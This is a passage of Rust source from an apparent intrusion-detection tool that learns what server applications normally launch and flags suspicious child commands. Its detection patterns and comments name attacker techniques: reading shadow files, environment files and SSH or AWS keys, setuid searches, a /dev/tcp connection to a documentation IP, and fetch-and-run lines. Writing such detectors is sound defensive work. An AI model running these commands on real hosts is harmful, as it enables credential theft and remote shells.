//! Applications that are their own server (Node.js, Python, Java, Go ...), and
//! what they start.
//!
//! Such an application starts a few programs, and always the same ones.
//! Somebody who can run code in it starts others. So what each of them runs is
//! learned, and something new is reported once; a short list of things that
//! hardly anybody but an intruder does is rated high.
//!
//! Which process is one is asked when it is first seen to take connections.
//! What it does to its name or its port after that changes nothing.

use super::code::{self, Given};
use super::commands::{self, assigns, base, in_temp, is_interpreter, makes_program, Cmd, AHEAD};
use super::secrets::names::{self, by_name, PATTERN_FIRST};
use super::told::Told;
use super::{fresh, same_program, sends, starts, without_numbers, Memory};
use crate::config::Config;
use crate::detect::line::{self, inner, split, without_redirections, Simple, Word};
use crate::detect::procs::{self, norm_name, program_name, Captured, Home};
use crate::detect::shells::{self, versioned};
use crate::util::{basename, clip};
use serde::{Deserialize, Serialize};
use std::cmp::Reverse;
use std::collections::{BTreeMap, HashMap, HashSet};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};
use tripvex_common::{Finding, Listener, ProcInfo, Severity};

pub const RULE: &str = "proc.app_shell";
/// The rules that ask which process is an application.
pub const ASKED_BY: &[&str] = &[RULE, super::metadata::RULE, super::secrets::RULE];

/// So many days an application is only watched. Weekly jobs are in it.
const LEARN: u64 = 7;
/// After so many days without it that begins again: what it ran before is
/// about to be forgotten (`Told`).
const AWAY: u64 = 14;
/// What the applications share that there was no more room for.
const OTHERS: &str = "others";
/// Somebody at work, and not two jobs of the same day.
const TOGETHER: Duration = Duration::from_secs(600);
/// So many findings that are not high a day, for one application.
const A_DAY: u32 = 3;
const MAX_APPS: usize = 128;
/// An application that fetches from more addresses fetches from anywhere.
const ADDRESSES: usize = 10;
/// So many new listeners of one user are looked into in a pass.
const LOOKS: u32 = 16;
/// Before this (in 2023) the clock has not been set.
const CLOCK_SANE: u64 = 1_700_000_000;

// ---------------------------------------------------------------- remembered

/// The applications of this host, and what they have run.
#[derive(Serialize, Deserialize, Default, Clone, Debug)]
#[serde(default)]
pub struct Known {
    apps: BTreeMap<String, Watched>,
    ran: Told,
    #[serde(skip)]
    changed: bool,
}

/// How long an application is known.
#[derive(Serialize, Deserialize, Default, Clone, Debug, PartialEq)]
#[serde(default)]
struct Watched {
    /// In seconds since 1970. 0: the clock did not say.
    since: u64,
    /// The last day it ran, and on how many it did. (A host can be off for a
    /// week, and its clock can jump.)
    last: u64,
    days: u64,
}

impl Known {
    pub fn take_changed(&mut self) -> bool {
        std::mem::take(&mut self.changed) | std::mem::take(&mut self.ran.changed)
    }

    /// Note that this one runs. Returns what it is remembered by.
    fn meet(&mut self, id: String, now: u64) -> String {
        let today = now / 86_400;
        let full = |known: &Known| !known.apps.contains_key(&id) && known.apps.len() >= MAX_APPS;
        if full(self) {
            self.apps.retain(|_, a| today <= a.last + 30);
        }
        // (No application pushes out what is known of another.)
        let id = if full(self) { OTHERS.into() } else { id };
        let before = self.apps.get(&id).cloned();
        let mut a = before.clone().unwrap_or_default();
        if now >= CLOCK_SANE {
            if a.since == 0 || a.since > now || today > a.last + AWAY {
                a = Watched {
                    since: now,
                    ..Watched::default()
                };
            }
            a.days += u64::from(a.last != today);
            a.last = today;
        }
        if before.as_ref() != Some(&a) {
            self.changed = true;
            self.apps.insert(id.clone(), a);
        }
        id
    }

    /// As if all of it had been so many days later (`Memory::runs_today`).
    pub(super) fn shift(&mut self, days: i64) {
        self.ran.shift(days);
        for a in self.apps.values_mut().filter(|a| a.since != 0) {
            a.since = a.since.saturating_add_signed(days * 86_400).max(1);
            a.last = a.last.saturating_add_signed(days);
        }
        self.changed = true;
    }

    /// For how many days it has been watched. (Of the `OTHERS` nobody knows.)
    fn days(&self, id: &str, now: u64) -> u64 {
        let a = self.apps.get(id).filter(|a| a.since != 0 && id != OTHERS);
        a.map_or(0, |a| {
            let since = now.saturating_sub(a.since) / 86_400;
            since.min(a.days.saturating_sub(1))
        })
    }
}

// --------------------------------------------------- which process is one

/// An application, as it was when it was first seen to take connections.
#[derive(Clone, Debug)]
pub struct App {
    id: String,
    home: Home,
    listens_on: String,
}

/// What is asked of the host, so that the rest can be tested.
pub struct Host<'a> {
    pub home: &'a dyn Fn(&ProcInfo) -> Option<Home>,
    pub listens: &'a dyn Fn(u32) -> Vec<(String, u16)>,
    /// Can only root have put this program there?
    pub roots: &'a dyn Fn(&ProcInfo) -> bool,
}

pub fn here<T>(f: impl FnOnce(&Host) -> T) -> T {
    f(&Host {
        home: &procs::system_service,
        listens: &|pid| listens(pid),
        roots: &|p| {
            let file = p.exe.trim_end_matches(" (deleted)");
            starts::whose_is(p, file) == starts::Whose::Roots
        },
    })
}

#[cfg(target_os = "linux")]
use crate::detect::net::{self, listens};
#[cfg(not(target_os = "linux"))]
fn listens(_pid: u32) -> Vec<(String, u16)> {
    Vec::new()
}

/// The applications of the last look: what they start has its arguments waited
/// for.
static WAITS: Mutex<Vec<u32>> = Mutex::new(Vec::new());

#[cfg(target_os = "linux")]
pub fn worth_a_wait(program: &str, ppid: u32) -> bool {
    // (Java starts everything through this one. While its arguments were
    // waited for, what it starts would be over.)
    if program.ends_with("/jspawnhelper") {
        return false;
    }
    let waits = WAITS.lock().unwrap_or_else(|e| e.into_inner());
    waits.contains(&ppid)
}

/// Programs that run what others wrote, and serve it.
const RUNTIMES: &[&str] = &[
    "node",
    "nodejs",
    "bun",
    "deno",
    "java",
    "jsvc",
    "python",
    "pypy",
    "ruby",
    "jruby",
    "truffleruby",
    "perl",
    "php",
    "dotnet",
    "beam.smp",
];
/// Where distributions put their programs. What is there and listens is a
/// daemon that others know better.
const DISTRIBUTIONS: &[&str] = &[
    "/usr/bin/",
    "/usr/sbin/",
    "/usr/lib",
    "/bin/",
    "/sbin/",
    "/lib",
    "/snap/",
    "/nix/store/",
    "/gnu/store/",
];
/// These hand out shells or run jobs: that is what they are for.
const FOR_PEOPLE: &[&str] = &[
    "code-server",
    "coder",
    "rserver",
    "openvscode-server",
    "jupyter",
    "jupyter-lab",
    "jupyter-notebook",
    "jupyterhub",
    "notebook",
    "ipykernel_launcher",
    ".vscode-server",
    ".cursor-server",
    "ttyd",
    "wetty",
    "gotty",
    "shellinabox",
    "cockpit-ws",
    "miniserv",
    "webmin",
    "usermin",
    "cpsrvd",
    "directadmin",
    "portainer",
    "rundeck",
    "act_runner",
    "teleport",
    "sshwifty",
    "guacd",
    "nomad",
];
/// So do these, or they run commands for whoever watches the host, or listen
/// for others (systemd in a container, for `ssh.socket`). Only where root put
/// the program there: anybody can call theirs `sshd`. (Then also next to an
/// application. Who is root in its container gains nothing by it: a program
/// that takes no connections is not looked at either.)
const DAEMONS: &[&str] = &[
    "sshd",
    "sshd-session",
    "sshd-auth",
    "dropbear",
    "tailscaled",
    "telnetd",
    "in.telnetd",
    "inetd",
    "xinetd",
    "nrpe",
    "zabbix_agentd",
    "zabbix_agent2",
    "splunkd",
    "k3s",
    "kubelet",
    "systemd",
];

fn runtime(a: &ProcInfo) -> bool {
    let program = norm_name(program_name(&a.exe));
    RUNTIMES.iter().any(|r| versioned(&program, r))
}

fn distributed(a: &ProcInfo) -> bool {
    DISTRIBUTIONS.iter().any(|d| a.exe.starts_with(d))
}

/// By name, by what it is called or where it lies.
fn for_people(a: &ProcInfo) -> bool {
    let mut names = fresh::names(a);
    names.extend(a.exe.split('/').map(norm_name));
    let words = a.cmdline.split_whitespace().take(4);
    names.extend(
        words
            .filter(|w| w.starts_with('/'))
            .flat_map(|w| w.split('/').map(norm_name)),
    );
    names.iter().any(|n| FOR_PEOPLE.contains(&n.as_str()))
}

/// Building, installing, starting services or handing out shells is what it is
/// there for.
fn runs_what_it_is_told(a: &ProcInfo) -> bool {
    fresh::builds(a)
        || (fresh::names(a).iter()).any(|n| procs::starts_services(n, &a.exe))
        || for_people(a)
}

/// Its script, module or archive, with the first word that it was given:
/// `uvicorn main:app`.
fn what_it_runs(a: &ProcInfo) -> String {
    let name = starts::name_of(a);
    let words: Vec<&str> = a.cmdline.split_whitespace().skip(1).collect();
    let found = match name.as_str() {
        "java" | "jsvc" => {
            let value = [
                "-cp",
                "-classpath",
                "--class-path",
                "-p",
                "--module-path",
                "--add-opens",
            ];
            let plain = (0..words.len()).find(|&i| {
                !words[i].starts_with(['-', '@']) && (i == 0 || !value.contains(&words[i - 1]))
            });
            plain.map(|i| words[i])
        }
        _ => match code::given(&name, &words) {
            Some((Given::Script(s) | Given::Module(s), _)) => Some(s),
            _ => None,
        },
    };
    let Some(what) = found else {
        return norm_name(&a.name);
    };
    let after = words.iter().skip_while(|w| **w != what).skip(1);
    let mut after = after.filter(|w| w.starts_with(|c: char| c.is_ascii_alphabetic()));
    match after.next() {
        Some(more) => format!("{} {}", what, more),
        None => what.to_string(),
    }
}

/// What an application is remembered by. It has to outlive an update, so for a
/// unit its name is all. A container's id does not last, and the program in it
/// stands for it.
fn id_of(home: &Home, a: &ProcInfo, port: Option<u16>) -> String {
    let what = || {
        let program = same_program(&norm_name(program_name(&a.exe)));
        format!("{} {}", program, same_program(&what_it_runs(a)))
    };
    let id = match home {
        Home::Unit(unit) => match unit.rsplit_once('/') {
            Some((guest, unit)) => format!("{}/{}", guest, without_numbers(unit)),
            None => without_numbers(unit),
        },
        // (Above that they are given out at random.)
        Home::Container(_) => {
            let port = port.filter(|p| *p < 32768).unwrap_or(0);
            format!("container {} {}", what(), port)
        }
        Home::System(guest) if guest.is_empty() => format!("host {}", what()),
        Home::System(guest) => format!("{} {}", guest, what()),
    };
    // (`Told` keeps 64 characters of it.)
    match id.chars().count() > 60 {
        true => {
            use sha2::{Digest, Sha256};
            let hash = tripvex_common::hex(&Sha256::digest(id.as_bytes())[..6]);
            format!("{}#{}", clip(&id, 40), hash)
        }
        false => id,
    }
}

/// A sign that the one who looks around is an intruder, new to an application.
struct Hint {
    app: String,
    sign: Sign,
    what: String,
    at: Instant,
}

#[derive(Default)]
pub struct Apps {
    /// The processes that were asked about. `None`: it is no application.
    seen: HashMap<(u32, u64), Option<Arc<App>>>,
    /// When to look into the containers again.
    next: Option<Instant>,
    hints: Vec<Hint>,
}

impl Apps {
    /// Is this process an application that takes connections itself?
    pub fn of(&self, pid: u32, start: u64) -> Option<&App> {
        self.seen.get(&(pid, start))?.as_deref()
    }

    /// Look at who takes connections. `listeners`: those of this host's own
    /// network; the ones in containers are added about once a minute.
    #[cfg(target_os = "linux")]
    pub fn look(
        &mut self,
        cfg: &Config,
        known: &mut Known,
        listeners: &[Listener],
        all: &[ProcInfo],
    ) {
        const EVERY: Duration = Duration::from_secs(60);
        let began = Instant::now();
        let mut listeners = listeners.to_vec();
        if self.next.is_none_or(|t| began >= t) {
            listeners.extend(net::in_containers(began + Duration::from_secs(2)));
            // At most a hundredth of the time goes into this.
            self.next = Some(Instant::now() + EVERY.max(began.elapsed() * 100));
        }
        here(|h| self.look_at(cfg, known, &listeners, all, h, tripvex_common::now()));
        let waits = self.seen.iter().filter(|(_, a)| a.is_some());
        let waits = waits.map(|((pid, _), _)| *pid).take(512).collect();
        *WAITS.lock().unwrap_or_else(|e| e.into_inner()) = waits;
    }

    #[cfg_attr(not(target_os = "linux"), allow(dead_code))]
    fn look_at(
        &mut self,
        cfg: &Config,
        known: &mut Known,
        listeners: &[Listener],
        all: &[ProcInfo],
        host: &Host,
        now: u64,
    ) {
        let by_pid: HashMap<u32, &ProcInfo> = all.iter().map(|p| (p.pid, p)).collect();
        self.seen
            .retain(|(pid, start), _| by_pid.get(pid).is_some_and(|p| p.start == *start));
        let mut ports: BTreeMap<u32, Vec<(String, u16)>> = BTreeMap::new();
        for l in listeners.iter().filter(|l| l.pid != 0) {
            ports
                .entry(l.pid)
                .or_default()
                .push((l.addr.clone(), l.port));
        }
        let mut asked: HashMap<&str, u32> = HashMap::new();
        for (pid, on) in &ports {
            let Some(p) = by_pid.get(pid).filter(|p| !p.exe.is_empty()) else {
                continue;
            };
            if self.seen.contains_key(&(p.pid, p.start)) {
                continue;
            }
            // (The others have to wait for the next pass, and only for those
            // of the same user.)
            let n = asked.entry(p.user.as_str()).or_default();
            *n += 1;
            if *n <= LOOKS {
                self.ask(cfg, known, p, &|| on.clone(), host, now);
            }
        }
        let live: HashSet<&str> = self
            .seen
            .values()
            .flatten()
            .map(|a| a.id.as_str())
            .collect();
        for id in live {
            known.meet(id.to_string(), now);
        }
    }

    /// Is it one? The answer holds for as long as the process lives, unless it
    /// takes no connections yet.
    fn ask(
        &mut self,
        cfg: &Config,
        known: &mut Known,
        a: &ProcInfo,
        ports: &dyn Fn() -> Vec<(String, u16)>,
        host: &Host,
        now: u64,
    ) -> Option<Arc<App>> {
        let mut is = || {
            if a.exe.is_empty() || procs::is_service(a, cfg).is_some() {
                return Some(None);
            }
            let Some(home) = (host.home)(a) else {
                return Some(None);
            };
            let own = matches!(home, Home::Container(_));
            let outside = own || !distributed(a);
            if !runtime(a) && !outside {
                return Some(None);
            }
            let program = norm_name(program_name(&a.exe));
            if DAEMONS.contains(&program.as_str()) && (host.roots)(a) {
                return Some(None);
            }
            // Next to an application whoever broke into it can start one under
            // any name.
            let near = match home {
                Home::System(_) => None,
                _ => self.seen.values().flatten().find(|o| o.home == home),
            };
            let near = near.cloned();
            if near.is_none() && runs_what_it_is_told(a) {
                return Some(None);
            }
            let mut on = ports();
            if on.is_empty() {
                return None;
            }
            on.sort_by_key(|(_, port)| *port);
            // Two that take connections in one container are one application:
            // the one that is known longest. Which was there first is chance.
            let mut id = id_of(&home, a, on.first().map(|o| o.1));
            let order = |id: &str| (Reverse(known.days(id, now)), id.to_string());
            match &near {
                Some(o) if order(&o.id) <= order(&id) => id = o.id.clone(),
                _ => id = known.meet(id, now),
            }
            let others = self.seen.values_mut().flatten();
            for o in others.filter(|o| near.is_some() && o.home == home && o.id != id) {
                Arc::make_mut(o).id = id.clone();
            }
            let address = |(ip, port): &(String, u16)| match ip.contains(':') {
                true => format!("[{}]:{}", ip, port),
                false => format!("{}:{}", ip, port),
            };
            let on: Vec<String> = on.iter().take(5).map(address).collect();
            Some(Some(Arc::new(App {
                id,
                home,
                listens_on: on.join(", "),
            })))
        };
        let is = is()?;
        self.seen.insert((a.pid, a.start), is.clone());
        is
    }
}

// ------------------------------------------------------------------ signs

/// How much a sign says.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Says {
    /// Hardly anybody but an intruder does this.
    Enough,
    /// Somebody looks around. Two of these are enough.
    Looks,
    /// An application may do it for its work. With one of `Looks` it is
    /// enough.
    Works,
    /// Nothing by itself, and nothing together with others: a visitor may have
    /// chosen the name in it.
    Little,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
struct Sign {
    name: &'static str,
    says: Says,
    why: &'static str,
}

const PROMPT: &str = "it started a shell without a command: somebody may be typing into it";

const fn sign(name: &'static str, says: Says, why: &'static str) -> Option<Sign> {
    Some(Sign { name, says, why })
}

/// These use a key and do not show it.
const USES_KEYS: &[&str] = &[
    "ssh",
    "scp",
    "sftp",
    "rsync",
    "git",
    "autossh",
    "ssh-keygen",
    "ssh-add",
    "sshfs",
    "rclone",
    "ansible",
    "ansible-playbook",
    "sshpass",
    "lftp",
];
/// Only say something, or something about the file.
const SAYS: &[&str] = &[
    "echo", "printf", "logger", "ls", "stat", "test", "[", "[[", "chmod", "chown", "mkdir",
];

/// The file in a word: `if=/etc/shadow`, `-d@/etc/shadow`, `file=@/etc/shadow`.
fn file_in(word: &str) -> Option<String> {
    let word = word.strip_prefix("file://").unwrap_or(word);
    if word.contains("://") {
        return None;
    }
    let path = match word.find('/') {
        Some(i) if i > 0 && word.starts_with('-') || word[..i].ends_with(['=', '@']) => &word[i..],
        _ => word,
    };
    let mut path = path.to_ascii_lowercase();
    for home in ["$home/", "${home}/"] {
        if let Some(rest) = path.strip_prefix(home) {
            path = format!("~/{}", rest);
        }
    }
    while path.contains("//") || path.contains("/./") {
        path = path.replace("/./", "/").replace("//", "/");
    }
    Some(path)
}

/// Does everybody have secrets in the file of this name?
fn holds_secrets(path: &str) -> bool {
    // (`..`: where that leads, a visitor may have chosen.)
    if path.contains("/../") {
        return false;
    }
    let system = [
        "/etc/shadow",
        "/etc/shadow-",
        "/etc/gshadow",
        "/etc/gshadow-",
    ];
    let environment = || {
        let of = path.strip_prefix("/proc/")?.strip_suffix("/environ")?;
        (of == "self" || of.bytes().all(|b| b.is_ascii_digit() || b == b'*')).then_some(())
    };
    let home = || {
        let below = path.strip_prefix("~/").or(path.strip_prefix("/root/"));
        below.or_else(|| path.strip_prefix("/home/")?.split_once('/').map(|(_, r)| r))
    };
    let at_home = |f: &str| {
        f.starts_with(".ssh/id_") && !f.ends_with(".pub")
            || f == ".aws/credentials"
            || f == ".local/share/fish/fish_history"
            || !f.contains('/') && by_name(f) == Some("history")
    };
    system.contains(&path) || environment().is_some() || home().is_some_and(at_home)
}

/// Does curl or wget send the file in this word? All else they are given is
/// text, and a visitor may have written it. (In lower case: `-T`, `-F`.)
fn sends_file(before: &str, a: &str) -> bool {
    const FILE: &[&str] = &["-t", "--upload-file", "--post-file", "--body-file"];
    let glued = a.split_once('=').map_or(a, |(option, _)| option);
    FILE.contains(&before)
        || FILE.contains(&glued)
        || a.starts_with(['@', '-']) && a.contains('@')
        || matches!(before, "-f" | "--form") && a.contains("=@")
        || a.starts_with("file://")
}

/// The names of secret files among what a program is given. `raw`: the same
/// arguments, not in lower case.
fn secrets(program: &str, args: &[&str], raw: &[&str], read: &[&str]) -> Option<(Sign, String)> {
    const WHY: &str = "it reads a file with passwords or keys";
    let shows = names::displays(program, &args.join(" "));
    let sends = matches!(program, "curl" | "wget");
    let mut before = "";
    let mut files = Vec::new();
    let given = match program {
        // (Never certain, see below. So also what it is told to look for.)
        "jq" | "yq" => (0..args.len()).collect(),
        _ => names::files_at(program, raw),
    };
    for a in given.iter().filter_map(|i| args.get(*i)) {
        // `curl --key x`: that one is used.
        let key = matches!(before, "--key" | "--cert" | "-e" | "--cacert" | "--pubkey");
        let text = sends && !sends_file(before, a);
        before = a;
        if !(key || text) {
            files.extend(file_in(a));
        }
    }
    let mut read = read.iter().filter_map(|f| file_in(f));
    if let Some(f) = read.find(|f| holds_secrets(f)) {
        return Some((sign("secrets", Says::Enough, WHY)?, f));
    }
    if USES_KEYS.contains(&program) || SAYS.contains(&program) {
        return None;
    }
    // (`jq --arg text ...`: not all it is given is a file.)
    let copies = match program {
        "dd" => true,
        "openssl" => matches!(args.first(), Some(&("enc" | "base64"))),
        "jq" | "yq" => false,
        _ => shows || sends,
    };
    if let Some(f) = files.iter().find(|f| copies && holds_secrets(f)) {
        return Some((sign("secrets", Says::Enough, WHY)?, f.clone()));
    }
    let tail = |f: &str| {
        ["/etc/shadow", "/etc/gshadow"]
            .iter()
            .any(|s| f.ends_with(s))
            || f.contains("/.ssh/id_") && !f.ends_with(".pub")
            || f.contains("/.aws/credentials")
    };
    let named = |f: &&String| holds_secrets(f) || shows && (by_name(f).is_some() || tail(f));
    let f = files.iter().find(named)?;
    let why = "it is given a file that by its name holds passwords or keys. A visitor can choose such a name for what they upload";
    Some((sign("secret_name", Says::Little, why)?, f.clone()))
}

const WIDE: &[&str] = &["/", "/etc", "/usr", "/home"];

/// Does this look for programs that run as root (`-perm -4000`), or for what
/// anybody can write to?
fn searches(args: &[&str]) -> Option<Sign> {
    let mut from = args.iter().take_while(|a| !a.starts_with(['-', '!', '(']));
    let wide = from.any(|d| *d == "/" || WIDE.contains(&d.trim_end_matches('/')));
    let perm = args.windows(2).find(|w| w[0] == "-perm").map(|w| w[1]);
    let as_root = perm.is_some_and(|m| {
        let bits = m.trim_start_matches(['-', '/', '+']);
        let bits = bits.strip_prefix('0').unwrap_or(bits);
        let digits = bits.len() == 4 && bits.bytes().all(|b| b.is_ascii_digit());
        let set = digits && matches!(bits.as_bytes()[0], b'2' | b'4' | b'6')
            || ["u=s", "g=s", "u+s", "g+s"]
                .iter()
                .any(|s| bits.contains(s));
        // (`! -perm 2775`: a shared folder is put in order.)
        set && (wide || bits.len() != m.len())
    });
    if as_root {
        let why = "it searches the disk for programs that run as root";
        return sign("setuid", Says::Enough, why);
    }
    // `-002`, `/222`, `o+w`, `-g=w`. (`/111` and `u+x` look for a program.)
    let others = perm.is_some_and(|m| {
        let m = m.trim_start_matches(['-', '/', '+']);
        let mut last = m.bytes().rev().take(2);
        match m.bytes().all(|b| b.is_ascii_digit()) {
            true => last.any(|b| matches!(b, b'2' | b'3' | b'6' | b'7')),
            false => m.split(',').any(|part| {
                let (who, what) = part.split_once(['+', '=']).unwrap_or(("", part));
                what.contains('w') && !matches!(who, "u")
            }),
        }
    });
    let writable = others || args.iter().any(|a| matches!(*a, "-writable" | "-nouser"));
    if writable && wide {
        let why = "it searches the system by permissions, which is how files that anybody can change are found";
        return sign("search", Says::Looks, why);
    }
    None
}

/// Is it kept from sight which program this is? (`/???/c?t`, `who\ami`)
fn hides(p: &Word) -> bool {
    let t = p.text.as_str();
    if p.slash {
        return true;
    }
    if !p.open {
        return false;
    }
    if t.starts_with('{') {
        return t.contains(',');
    }
    let Some((dir, file)) = t.rsplit_once('/').filter(|_| t.starts_with('/')) else {
        return false;
    };
    // Only what stands for a letter. In /usr/lib/jvm/java-*-openjdk/bin/java
    // and /usr/pgsql-1[0-9]/bin/pg_dump it stands for a version.
    let letter = |c: &str| {
        let mut before = 'a';
        c.chars().any(|c| {
            let hides = matches!(c, '?' | '*' | '[') && before.is_ascii_alphabetic();
            before = c;
            hides
        })
    };
    letter(file) || dir.split('/').any(|c| letter(c.trim_end_matches('*')))
}

/// Is `su` told what to run? (`su - app -c x`, `su - app /srv/x.sh`)
fn runs_something(args: &[&str]) -> bool {
    let command = |a: &&str| match a.strip_prefix("--") {
        Some(long) => long.contains("command"),
        None => a.starts_with('-') && a.contains('c'),
    };
    let value = |i: usize| i > 0 && matches!(args[i - 1], "-s" | "--shell" | "-g" | "-w");
    let plain = (0..args.len()).filter(|&i| !args[i].starts_with('-') && !value(i));
    args.iter().any(command) || plain.count() > 1
}

/// Does the code after this option join a connection and a shell? (To look up
/// this host's name or to wait for a port takes a socket as well.)
fn gives_a_shell(option: &str, args: &[&str]) -> bool {
    let at = args.iter().position(|a| a.starts_with(option));
    let code = at.and_then(|i| args.get(i + 1)).copied().unwrap_or("");
    let has = |any: &[&str]| any.iter().any(|w| code.contains(w));
    let starts = [
        "process", "dup2", "fileno", "pty", "exec", "spawn", "popen", "system", "/bin/",
    ];
    has(&["socket"]) && has(&starts)
}

/// What one command shows, and in few words which one it was. `words`: with
/// the program, in lower case; `raw`: as they are.
fn sign_of(words: &[&str], raw: &[&str]) -> Option<(Sign, String)> {
    let raw = Cmd::of(without_redirections(raw).0);
    let raw = raw.program().map_or(&[][..], |(_, args)| args);
    let (words, read) = without_redirections(words);
    let own = &words[words.iter().position(|w| !assigns(w)).unwrap_or(0)..];
    let first = base(own.first().copied().unwrap_or(""));
    let rest = own.get(1..).unwrap_or_default();
    let plain = |s: Option<Sign>, name: &str| s.map(|s| (s, name.to_string()));
    let as_root = || {
        let why = "it asks what it may do as root, or becomes root";
        sign("root", Says::Enough, why)
    };
    if matches!(first, "env" | "printenv") && rest.is_empty() {
        let why = "it lists its environment, which is where many applications keep their keys";
        return plain(sign("environment", Says::Looks, why), first);
    }
    let cmd = Cmd::of(words.clone());
    let Some((p, args)) = cmd.program() else {
        // (`sudo -i -u postgres pg_dump app` runs that, and no more.)
        let asks = |a: &&str| match a.strip_prefix("--") {
            Some(long) => matches!(long, "list" | "login" | "shell"),
            None => a.starts_with('-') && a.contains(['l', 'i', 's']),
        };
        if matches!(first, "sudo" | "doas") && rest.iter().any(asks) {
            return plain(as_root(), first);
        }
        return secrets("", &[], &[], &read);
    };
    let p = base(p);
    let gives = |o: &[&str]| args.iter().any(|a| o.contains(a));
    let found = match p {
        "id" if args.is_empty() => {
            let why = "it asks which account it runs as, the usual proof that a break-in worked";
            sign("id", Says::Enough, why)
        }
        "whoami" => sign("whoami", Says::Looks, "it asks which account it runs as"),
        "su" if !runs_something(args) => as_root(),
        "capsh" | "getcap" if gives(&["--print", "-r", "-rv", "/"]) => {
            let why = "it looks for special rights that it, or a program, may have";
            sign("capabilities", Says::Enough, why)
        }
        "nsenter" => {
            let why = "it goes into other containers, or out of its own";
            sign("container", Says::Enough, why)
        }
        "crontab" => sign(
            "cron",
            Says::Looks,
            "it looks at scheduled jobs, or changes them",
        ),
        "find" => searches(args),
        "cat" | "head" | "tail" | "less" | "more" | "strings" | "base64"
            if args
                .iter()
                .filter_map(|a| file_in(a))
                .any(|f| f == "/etc/passwd" || f.starts_with("/etc/sudoers")) =>
        {
            let why = "it reads the list of accounts, or what they may do as root";
            sign("accounts", Says::Looks, why)
        }
        _ => match code::given(p, args) {
            Some((Given::Code(o), _)) if is_interpreter(p) && gives_a_shell(o, args) => {
                let why =
                    "it runs code from its command line that gives somebody on the network a shell";
                sign("network", Says::Enough, why)
            }
            _ => None,
        },
    };
    match found {
        Some(s) => {
            let more = match s.name {
                "accounts" if gives(&["/etc/passwd"]) => " /etc/passwd",
                "setuid" => " -perm",
                _ => "",
            };
            plain(Some(s), &format!("{}{}", p, more))
        }
        None => secrets(p, args, raw, &read)
            .map(|(s, f)| (s, format!("{} {}", p, clip(&f, 60)).trim().to_string())),
    }
}

/// `wget -O x https://... && sh x`: it runs what it has just fetched.
fn runs_what_it_saved(cmds: &[Cmd]) -> bool {
    let mut saved: Vec<&str> = Vec::new();
    for c in cmds {
        let Some((p, args)) = c.program() else {
            continue;
        };
        let runs =
            procs::is_shell(base(p)) || is_interpreter(base(p)) || matches!(p, "." | "source");
        let script = args.iter().find(|a| runs && !a.starts_with('-')).copied();
        let started = script.or(p.contains('/').then_some(p));
        // (`curl -o /usr/local/bin/x ... && chmod +x ... && x --version`)
        let tells = matches!(args, ["--version" | "-version" | "--help"]);
        if !tells && started.is_some_and(|f| saved.contains(&f.trim_start_matches("./"))) {
            return true;
        }
        if matches!(base(p), "curl" | "wget") {
            saved.extend(args.iter().map(|a| match a.contains("://") {
                true => base(a),
                false => a.trim_start_matches("./"),
            }));
        }
    }
    false
}

const IN_TEMP: &str = "it runs a file from a temp directory";

/// Does this command start a shell that takes its commands from outside?
fn prompt(c: &Cmd) -> bool {
    let (words, read) = without_redirections(&c.words);
    let cmd = Cmd::of(words);
    cmd.program().is_some_and(|(p, args)| {
        let shell = procs::is_shell(&norm_name(base(p)));
        shell && read.is_empty() && code::shell(args) == Given::Input
    })
}

/// Everything in this line that an intruder does.
fn signs(line: &str, simple: &[Simple]) -> Vec<(Sign, String)> {
    let mut out: Vec<(Sign, String)> = Vec::new();
    let lower = |w: &Word| w.text.to_ascii_lowercase();
    let texts: Vec<Vec<String>> = (simple.iter())
        .map(|c| c.words.iter().map(lower).collect())
        .collect();
    let all: Vec<Cmd> = (simple.iter().zip(&texts))
        .map(|(c, t)| Cmd {
            after: c.after,
            left: c.left,
            words: t.iter().map(String::as_str).collect(),
        })
        .collect();
    // `exec 5<>/dev/tcp/192.0.2.1/443`
    if line::sockets(line) != line::Sockets::Harmless {
        let why = "it opens a network connection from a shell";
        out.extend(sign("network", Says::Enough, why).map(|s| (s, "/dev/tcp".into())));
    }
    for (c, s) in all.iter().zip(simple) {
        let at = c
            .words
            .iter()
            .position(|w| !assigns(w) && !AHEAD.contains(&base(w)));
        let glued = |w: &Word| {
            let low = lower(w);
            w.open && !assigns(&w.text) && ["$ifs", "${ifs"].iter().any(|v| low.find(v) > Some(0))
        };
        if at.is_some_and(|i| hides(&s.words[i])) || s.words.iter().any(glued) {
            let why = "it is written so that a filter does not see which program it runs";
            let what = at.map_or(String::new(), |i| clip(&s.words[i].text, 40));
            out.extend(sign("hides", Says::Enough, why).map(|s| (s, what)));
        }
        let raw: Vec<&str> = s.words.iter().map(|w| w.text.as_str()).collect();
        out.extend(sign_of(&c.words, &raw));
        if c.after != "|" && prompt(c) {
            out.extend(sign("prompt", Says::Enough, PROMPT).map(|s| (s, String::new())));
        }
    }
    // (What it says about the network is judged above, word by word.)
    let quiet = line.to_ascii_lowercase();
    let quiet = quiet
        .replace("/dev/tcp/", "")
        .replace("/dev/udp/", "")
        .replace("socket", "");
    let program = |c: &Cmd| c.program().map(|(p, _)| base(p).to_string());
    let what = all.iter().filter_map(program).find(|p| p != "cd");
    let what = what.unwrap_or_default();
    let runs_in_temp = all
        .iter()
        .any(|c| c.program().is_some_and(|(p, _)| in_temp(p)));
    // A named pipe is a remote shell only with a shell at one end. Two
    // programs that pass on a video use one too.
    let typed = all.iter().any(prompt);
    let without = |drop: &dyn Fn(&Cmd) -> bool| -> Vec<Cmd> {
        all.iter().filter(|c| !drop(c)).cloned().collect()
    };
    let pipes = |c: &Cmd| !typed && program(c).as_deref() == Some("mkfifo");
    let why = commands::odd(&quiet, &without(&pipes));
    let run_at_once = commands::odd(&quiet, &without(&|c| pipes(c) || makes_program(c)));
    for (i, w) in why.iter().enumerate() {
        if why[..i].contains(w) {
            continue;
        }
        let s = match () {
            _ if *w == IN_TEMP => sign("temp", Says::Works, w),
            // `curl -o /usr/local/bin/yt-dlp ... && chmod a+rx ...`: how some
            // programs update themselves.
            _ if w.starts_with("it fetches") && !runs_in_temp && !run_at_once.contains(w) => {
                let why = "it fetches a file and makes it a program";
                sign("download", Says::Works, why)
            }
            // (`node /srv/app/.next/standalone/server.js &`)
            _ if w.starts_with("it starts a hidden") && !why.contains(&IN_TEMP) => {
                sign("hidden", Says::Works, w)
            }
            _ => sign("odd", Says::Enough, w),
        };
        out.extend(s.map(|s| (s, what.clone())));
    }
    if runs_what_it_saved(&all) {
        let why = "it fetches something and runs it";
        out.extend(sign("odd", Says::Enough, why).map(|s| (s, "curl or wget".into())));
    }
    let mut once = HashSet::new();
